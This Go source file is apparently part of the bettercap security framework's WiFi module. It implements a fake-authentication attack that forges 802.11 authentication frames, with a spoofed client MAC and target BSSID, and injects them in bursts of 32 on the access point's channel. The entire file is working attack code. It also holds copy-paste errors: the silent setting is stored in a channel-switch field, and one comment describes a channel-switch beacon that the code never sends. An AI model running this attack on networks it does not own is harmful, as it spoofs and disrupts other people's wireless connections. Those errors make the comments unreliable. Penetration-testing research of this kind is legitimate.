package wifi

import (
	"bytes"
	"fmt"
	"net"

	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"
)

func (mod *WiFiModule) isFakeAuthSilent() bool {
	if err, is := mod.BoolParam("wifi.fake_auth.silent"); err != nil {
		mod.Warning("%v", err)
	} else {
		mod.csaSilent = is
	}
	return mod.csaSilent
}

func (mod *WiFiModule) sendFakeAuthPacket(bssid, client net.HardwareAddr) {
	err, pkt := packets.NewDot11Auth(client, bssid, 0)
	if err != nil {
		mod.Error("could not create authentication packet: %s", err)
		return
	}
	for i := 0; i < 32; i++ {
		mod.injectPacket(pkt)
	}
}

func (mod *WiFiModule) startFakeAuth(bssid, client net.HardwareAddr) error {
	// if not already running, temporarily enable the pcap handle
	// for packet injection
	if !mod.Running() {
		if err := mod.Configure(); err != nil {
			return err
		}
		defer mod.handle.Close()
	}

	if err := mod.requiresInjection("wifi.fake-auth"); err != nil {
		return err
	}

	var ap *network.AccessPoint
	var snapshot network.StationSnapshot

	for _, _ap := range mod.Session.WiFi.List() {
		candidate := _ap.Snapshot()
		if bytes.Equal(candidate.HW, bssid) {
			ap = _ap
			snapshot = candidate
		}
	}

	if ap == nil {
		return fmt.Errorf("%s is an unknown BSSID", bssid.String())
	}

	mod.writes.Add(1)
	go func() {
		defer mod.writes.Done()

		if mod.Running() {
			logger := mod.Info
			if mod.isFakeAuthSilent() {
				logger = mod.Debug
			}
			logger("fake authentication attack in AP: %s client: %s", snapshot.Hostname, client.String())
			// send the beacon frame with channel switch announce element id
			mod.onChannel(snapshot.Channel, func() {
				mod.sendFakeAuthPacket(bssid, client)
			})
		}
	}()
	return nil
}
